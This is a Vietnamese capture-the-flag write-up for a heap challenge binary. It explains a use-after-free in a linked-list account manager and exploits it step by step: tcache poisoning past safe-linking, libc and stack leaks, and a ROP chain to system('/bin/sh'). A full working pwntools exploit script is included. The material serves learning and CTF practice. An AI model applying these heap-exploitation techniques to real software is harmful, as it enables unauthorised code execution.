# Nguồn tham khảo ý tưởng khai thác

*HackTricks*: [Tcache Bin Attack](https://hacktricks.wiki/en/binary-exploitation/libc-heap/tcache-bin-attack.html)

# GENERAL

- Binary file : KCSC_Telecomunicaton_Revenge

- Architecture: x86-64

- Vulnerable: Use-After-Free

## Mitigation

<img width="802" height="242" alt="image" src="https://github.com/user-attachments/assets/e1ee7503-5d7c-43aa-94d3-9f62b54406e4" />

# IDA

<img width="560" height="317" alt="image" src="https://github.com/user-attachments/assets/4eb43f15-432b-4fcb-8ba3-3e42bed99d37" />


- Cấu trúc dữ liệu mà người dùng tương tác xuyên suốt chương trình là `User`. Tổng nội dung là 0x78 BYTES. Cấu trúc dữ liệu này phục vụ cho việc tạo danh sách liên kết các phần tử nối với nhau qua con trỏ `*next` và `*prev`.

Ngoài ra có các dữ liệu được khởi tạo khác:

- Con trỏ `*head` là con trỏ đầu đến danh sách.

- Con trỏ `*curent_user` là con trỏ đến phần tử hiện tại.

<br>

### Hàm main:

<img width="1240" height="876" alt="image" src="https://github.com/user-attachments/assets/6dab4627-f778-459d-95f5-3341e870ef65" />

Chương trình khởi tạo một vòng lặp while, hiển thị menu và cho người dùng nhập lựa chọn qua biến choice. Dựa trên biến choice mà chương trình sẽ chuyển hướng đến các hàm khác.
Vòng lặp chỉ kết thúc khi người dùng nhập 11.
# BUG DETECTION

### `delete_account()`
<img width="690" height="422" alt="image1" src="https://github.com/user-attachments/assets/ee96a2f1-353c-4411-8aa5-e13976bdcd2f" />

Đầu tiên trong hàm `delete_account()`, có một điểm bất thường là khi phần tử hiện tại được free thì chỉ có con trỏ `*next` của phần tử trước bị ghi đè.

Trong khi cấu trúc của danh sách có dạng: 

<img width="1740" height="467" alt="image" src="https://github.com/user-attachments/assets/c0b2bdd2-26da-4bf1-ad17-c2e9d6dce531" />

Tức nếu `*current_user` là user2 thì có tận 2 con trỏ liên kết tới nó:

- user1->next
- user3->prev

Nếu có lệnh nào truy cập `*prev` thì cũng sẽ có khả năng truy cập phần tử đã bị free.

### `switch_account()`
<img width="1050" height="632" alt="image" src="https://github.com/user-attachments/assets/ef806b8b-8d77-4fbf-b6f5-0596defe86f2" />

 Chú ý cách mà chương trình duyệt danh sách. Mỗi khi kiểm tra xong 1 phần tử thì sẽ chuyển đến con trỏ `*prev`.

 Nếu các phần tử trước đó đã bị free thì thông qua `*prev` vẫn có thể truy cập ngược lại, tạo ra lỗ hổng Use-After-Free.

# EXPLOIT

## 1. HEAP LEAK
Khi đã có lỗ hổng Use-After-Free thì có thể khai thác bins. Nhưng trước tiên cần có địa chỉ Heap: 

<img width="577" height="262" alt="image" src="https://github.com/user-attachments/assets/0ed5058f-0ff9-4ca2-8c06-b52e2d36c3bf" />

Trong hàm `show_account_info()` thì có một số thành phần được in ra bằng format `%s`. Nếu không gặp NULL BYTE thì sẽ tiếp tục in.

<img width="552" height="222" alt="image2" src="https://github.com/user-attachments/assets/339624d8-d02b-48f9-9cbc-1731e18f1987" />

Nếu tạo 1 tài khoản nhập full BYTE không có NULL rồi dùng `show_account_info()` thì có thể nối chuỗi leak Heap ở con trỏ `*next` .

Script:
```py
p.sendlineafter(b'choice:',b'1')    //Tạo tài khoản
p.sendafter(b'username:',b'A'*0x20)
p.sendafter(b'password:',b'A'*0x20)
p.sendafter(b'number:',b'A'*0x10)
p.sendlineafter(b'balance:',str(0x1010101010101010).encode())
p.sendlineafter(b'(MB):',str(0x1010101010101010).encode())
p.sendlineafter(b'minutes:',str(0x1010101010101010).encode())

p.sendlineafter(b'choice:',b'2')    //đăng nhập 
p.sendafter(b'username:',b'A'*0x20)
p.sendafter(b'password:',b'A'*0x20)

p.sendlineafter(b'choice:',b'5')    //gọi show_account_info()
p.recvuntil(b'\x10'*0x18)
heap_leak=u64(p.recv(6)+b'\x00\x00')
log.info('Heap Leak:'+hex(heap_leak))
```

<img width="1046" height="650" alt="image" src="https://github.com/user-attachments/assets/d5d2380b-35d6-4650-a8fd-709affc1de56" />

## 2. LIBC LEAK

Bây giờ ta có thể nhắm vào các dữ liệu đã free để khai thác. Mục tiêu tiếp theo cần có là địa chỉ libc.

Hướng để leak địa chỉ libc:

Safe-Linking → Fake chunk → Thay đổi chunk size → Unsorted Bin → main_arena → Libc Leak.

### Safe-Linking
<img width="806" height="445" alt="image3" src="https://github.com/user-attachments/assets/805b6291-e89c-4fe4-9d9e-b65b9e76deff" />

Trong mỗi chunk của tcache bins sẽ được gán một con trỏ đến chunk sau. Con trỏ này được mã hóa để tránh bị tấn công.

    result = destination ^ ( pos >> 12 )

- result: giá trị mã hóa
- destination: địa chỉ chunk được trỏ đến
- pos: địa chỉ tại đó chứa giá trị mã hóa

Vì đã có địa chỉ Heap nên có thể ngụy tạo giá trị mã hóa trên để tạo con trỏ đến fake chunk.

Với khả năng hijack này trong heap thì ta có thể điều khiển, ghi đè những dữ liệu quan trọng.

### Fake chunk - chunk size overwrite

<img width="702" height="442" alt="image4" src="https://github.com/user-attachments/assets/08274f9d-9616-48b8-831b-6400a66b1c50" />

Như hình trên là 2 tài khoản đầu vừa tạo và free được đưa vào tcache bins. Nội dung của chunk đầu là ở địa chi `0x57894ee70320`, giới hạn nhập không thể ghi đè đến chunk size của chunk sau được.

Đưa địa chỉ `0x57894ee70340` vào làm fake chunk trong tcache bins. Từ đó ghi đè được chunk size của chunk nằm sau đó
thành hơn 0x411 để vượt quá sức chứa tcache bins và fast bins. Mục đích là đẩy chunk đó xuống unsorted bins.

- Script:

Tạo 20 tài khoản để khi thay đổi chunk size nó sẽ overlap xuống các chunk sau.
```py
for i in range(20):
    p.sendlineafter(b'choice:',b'1')
    p.sendafter(b'username:',f'{i}'.encode())
    p.sendafter(b'password:',f'{i}'.encode())
    p.sendafter(b'number:',f'{i}'.encode())
    p.sendlineafter(b'balance:',f'{i}'.encode())
    p.sendlineafter(b'(MB):',f'{i}'.encode())
    p.sendlineafter(b'minutes:',f'{i}'.encode())
```
Free 2 tài khoản để lúc sau thực hiện fake chunk:
```py
for i in range(2):
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username',f'{i}'.encode())
    p.sendafter(b'password',f'{i}'.encode())
    p.sendlineafter(b'choice:',b'8')
```
Tìm lại username và password của các chunk đã giải phóng bằng `show_list_of_accounts()`:
```py
p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username',b'2')
p.sendafter(b'password',b'2')
p.sendlineafter(b'choice:',b'6')
p.recvuntil(b'Phone: 2')
p.recvuntil(b'Username: ')
name1=u64(p.recv(6)+b'\x00\x00')
print(hex(name1))
```
Fake chunk đến địa chỉ muốn ghi đè:
```py
pos=heap_leak+0x100
user0=heap_leak+0xa0
xor=user0^((pos)>>12)
log.info('fake chunk:'+hex(user0))
p.sendlineafter(b'choice:',b'7')
p.sendafter(b'username',p64(name1))
p.sendafter(b'password',b'1')
p.sendlineafter(b'choice:',b'4')
p.sendafter(b'username:',p64(xor))
p.sendafter(b'password:',b'1')
p.sendafter(b'number:',b'1')
```

Trong tcache bins lúc này:

<img width="907" height="641" alt="image" src="https://github.com/user-attachments/assets/7e62fc1d-758e-4489-88b2-af4546b62f4c" />

Địa chỉ mà ta muốn ghi đè đã được đưa vào danh sách. Nếu địa chỉ này được malloc dùng tạo tài khoản thì ta có khả năng chi phối toàn bộ vùng màu đỏ, bao gồm cả chunk size.
Bây giờ tạo tài khoản để ghi đè chunk size.

- Script:
  
Malloc lần 1 đẩy chunk đầu trong tcache bins ra :
```py
p.sendlineafter(b'choice:',b'1')     
p.sendafter(b'username:',p64(name1))
p.sendafter(b'password:',b'9')
p.sendafter(b'number:',b'9')
p.sendlineafter(b'balance:',b'9')
p.sendlineafter(b'(MB):',b'9')
p.sendlineafter(b'minutes:',b'9')
```
Malloc lần 2 để tạo fake chunk, chỉ ghi đè chunk size và giữ lại các dữ liệu khác để tránh lỗi:
```py
p.sendlineafter(b'choice:',b'1')
p.sendafter(b'username:',b'a')
p.sendafter(b'password:',b'a')
p.sendafter(b'number:',f'{pos}'.encode())
p.sendlineafter(b'balance:',f'{heap_leak}'.encode())
p.sendlineafter(b'(MB):',f'{0x701}'.encode())
p.sendlineafter(b'minutes:',f'{name1}'.encode())
```
Bây giờ thì chunk size đã bị ghi đè thành 0x701:

<img width="672" height="322" alt="image" src="https://github.com/user-attachments/assets/d719cbda-562b-4b84-8320-4f2699ab703b" />

Khi free thì nó sẽ được đưa vào unsorted bins

```py
p.sendlineafter(b'choice:',b'8')
```
<br>

### Leak main_arena - libc
<img width="927" height="252" alt="image5" src="https://github.com/user-attachments/assets/fd0576b8-386d-46d1-8049-63166f6d6755" />

Chunk mà ta thay đổi chunk size đã được đẩy vào unsorted bins. Lúc này mới xuất hiện `main_arena` là địa chỉ libc mà ta cần.

<br>

<img width="997" height="505" alt="image6" src="https://github.com/user-attachments/assets/eea8ea47-de6c-4d13-9058-338ddbbc0c71" />

Hàm `contact_admin()` có gọi `malloc(0x200)`.

`malloc()` sẽ tìm các chunk trong bins để lấy chunk có size đáp ứng được 0x210. Mà trong unsorted có sẵn chunk 0x701 lúc này sẽ bị cắt đi 0x200 đầu để cấp phát.

Chunk được cấp phát xong vẫn giữ nguyên `main_arena` bên trong. Chỉ cần nhập 8 BYTE không NULL thì có thể chạy print với format `%s` leak địa chỉ đằng sau.

- Script:

Đăng nhập vào tài khoản bất kì rồi gọi `contact_admin()`:
```py
p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'a')
p.sendafter(b'password:',b'a')
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',b'b'*8)

p.recvuntil(b'b'*8)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x21b10a
p.sendlineafter(b'history?',b'0')
log.info('libc.address:'+hex(libc.address))
```
Lúc này đã có được địa chỉ libc:

<img width="950" height="701" alt="image" src="https://github.com/user-attachments/assets/bc5fa8dc-c083-4894-90ea-cff4c429afee" />

## 3. Stack leak
Đã có libc base để gọi system nhưng trước tiên cần có nơi để thực thi. Có thể tìm libc.sym['environ'] để leak stack rồi tính offset đến saved rip để ghi đè.

Nãy ta đã overlap 0x701 lên các chunk nhỏ phía sau.
Nếu gọi `contact_admin()` thì có thể ghi đè 0x200 BYTES lên các chunk nhỏ đó.

Tức ta hoàn toàn có khả năng ghi đè các con trỏ `*next` và `*prev`. Sau đó gọi lệnh đăng nhập rồi in dữ liệu ra.

<img width="941" height="367" alt="image" src="https://github.com/user-attachments/assets/f7f79a82-2424-4dba-902e-bcd565a1014b" />

Khi ghi đè con trỏ thì lấy cách trước biến environ 0x40 BYTES để username và password giá trị NULL để đăng nhập dễ dàng. 

- Script:
```py
payload=b'A'*8
payload+=p64(libc.sym['environ']-0x40)   //ghi đè con trỏ *next
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',payload)
p.sendlineafter(b'history?',b'0')

p.sendlineafter(b'choice:',b'2')       //login
p.sendafter(b'username:',b'\x00')
p.sendafter(b'password:',b'\x00')
p.sendlineafter(b'choice:',b'5')      //show_account_info()

p.recvuntil(b'Phone: ')
stack_leak=u64(p.recv(6)+b'\x00\x00')
saved_rbp=stack_leak-0x128
log.info('stack leak:'+hex(stack_leak))
```

<img width="962" height="930" alt="image" src="https://github.com/user-attachments/assets/dee974d3-882a-4b4c-95bd-0e5db8e52b83" />

## 4. SAVED RIP OVERWRITE

<img width="957" height="942" alt="Screenshot 2026-12-15 171521(1)" src="https://github.com/user-attachments/assets/7336fd74-94bf-4105-a4c9-bde2e98dc131" />

Tính offset từ địa chỉ stack leak được đến saved_rbp, vì tại đây ta xác định được các giá trị cố định để làm username và password.

- username: 1
- password: 0x100000000

Bây giờ ghi đè địa chỉ saved_rbp vào con trỏ `*next` để login rồi edit. Ghi đè saved_rip bằng payload system('/bin/sh').

- Script:

Ghi đè con trỏ stack vào `*next`:
```py
saved_rbp=stack_leak-0x128
payload=p64(saved_rbp)*2
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',payload)
p.sendlineafter(b'history?',b'0')
```

Login:
```py
p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'\x01')
p.sendafter(b'password:',p64(0x100000000))
```
Ghi đè saved_rip và exit:
```py
pop_rdi=libc.address+0x000000000002a3e5
ret=libc.address+0x0000000000029139
payload=p64(1)
payload+=p64(ret)
payload+=p64(pop_rdi) + p64(next(libc.search('/bin/sh')))
p.sendlineafter(b'choice:',b'4')
p.sendafter(b'username:',payload)
p.sendafter(b'password:',p64(libc.sym['system']))
p.sendafter(b'number:',b'9')

p.sendlineafter(b'choice:',b'11')
```

# Result

<img width="1123" height="792" alt="image" src="https://github.com/user-attachments/assets/3473a5a6-c1d2-4ebb-a526-138eb0fa7ef9" />

# Scipt python:

```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./KCSC_Telecomunication_Revenge_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-linux-x86-64.so.2",checksec=False)
context.binary = exe
p=process(exe.path)

#Heap leak
p.sendlineafter(b'choice:',b'1')
p.sendafter(b'username:',b'A'*0x20)
p.sendafter(b'password:',b'A'*0x20)
p.sendafter(b'number:',b'A'*0x10)
p.sendlineafter(b'balance:',str(0x1010101010101010).encode())
p.sendlineafter(b'(MB):',str(0x1010101010101010).encode())
p.sendlineafter(b'minutes:',str(0x1010101010101010).encode())

p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'A'*0x20)
p.sendafter(b'password:',b'A'*0x20)


p.sendlineafter(b'choice:',b'5')
p.recvuntil(b'\x10'*0x18)
heap_leak=u64(p.recv(6)+b'\x00\x00')
log.info('Heap Leak:'+hex(heap_leak))

#Use-After-Free
for i in range(20):
    p.sendlineafter(b'choice:',b'1')
    p.sendafter(b'username:',f'{i}'.encode())
    p.sendafter(b'password:',f'{i}'.encode())
    p.sendafter(b'number:',f'{i}'.encode())
    p.sendlineafter(b'balance:',f'{i}'.encode())
    p.sendlineafter(b'(MB):',f'{i}'.encode())
    p.sendlineafter(b'minutes:',f'{i}'.encode())

for i in range(2):
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username',f'{i}'.encode())
    p.sendafter(b'password',f'{i}'.encode())
    p.sendlineafter(b'choice:',b'8')
    
p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username',b'2')
p.sendafter(b'password',b'2')
p.sendlineafter(b'choice:',b'6')

p.recvuntil(b'Phone: 2')
p.recvuntil(b'Username: ')
name1=u64(p.recv(6)+b'\x00\x00')
print(hex(name1))

#FAKE CHUNK 

pos=heap_leak+0x100
user0=heap_leak+0xa0
xor=user0^((pos)>>12)
log.info('fake chunk:'+hex(user0))
p.sendlineafter(b'choice:',b'7')
p.sendafter(b'username',p64(name1))
p.sendafter(b'password',b'1')
p.sendlineafter(b'choice:',b'4')
p.sendafter(b'username:',p64(xor))
p.sendafter(b'password:',b'1')
p.sendafter(b'number:',b'1')

p.sendlineafter(b'choice:',b'1')
p.sendafter(b'username:',p64(name1))
p.sendafter(b'password:',b'9')
p.sendafter(b'number:',b'9')
p.sendlineafter(b'balance:',b'9')
p.sendlineafter(b'(MB):',b'9')
p.sendlineafter(b'minutes:',b'9')

p.sendlineafter(b'choice:',b'1')
p.sendafter(b'username:',b'a')
p.sendafter(b'password:',b'a')
p.sendafter(b'number:',f'{pos}'.encode())
p.sendlineafter(b'balance:',f'{heap_leak}'.encode())
p.sendlineafter(b'(MB):',f'{0x701}'.encode())
p.sendlineafter(b'minutes:',f'{name1}'.encode())

p.sendlineafter(b'choice:',b'8')

#LIBC LEAK
p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'a')
p.sendafter(b'password:',b'a')
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',b'b'*8)

p.recvuntil(b'b'*8)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x21b10a
p.sendlineafter(b'history?',b'0')
log.info('libc leak:'+hex(libc_leak))
log.info('libc.address:'+hex(libc.address))


#STACK LEAK

payload=b'A'*8
payload+=p64(libc.sym['environ']-0x40)
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',payload)
p.sendlineafter(b'history?',b'0')

p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'\x00')
p.sendafter(b'password:',b'\x00')
p.sendlineafter(b'choice:',b'5')

p.recvuntil(b'Phone: ')
stack_leak=u64(p.recv(6)+b'\x00\x00')
log.info('stack leak:'+hex(stack_leak))

#SAVED RIP OVERWRITE
saved_rbp=stack_leak-0x128
payload=p64(saved_rbp)*2
p.sendlineafter(b'choice:',b'10')
p.sendlineafter(b'you?',payload)
p.sendlineafter(b'history?',b'0')

p.sendlineafter(b'choice:',b'2')
p.sendafter(b'username:',b'\x01')
p.sendafter(b'password:',p64(0x100000000))

pop_rdi=libc.address+0x000000000002a3e5
ret=libc.address+0x0000000000029139
payload=p64(1)
payload+=p64(ret)
payload+=p64(pop_rdi) + p64(next(libc.search('/bin/sh')))
p.sendlineafter(b'choice:',b'4')
p.sendafter(b'username:',payload)
p.sendafter(b'password:',p64(libc.sym['system']))
p.sendafter(b'number:',b'9')

p.sendlineafter(b'choice:',b'11')

p.interactive()
```



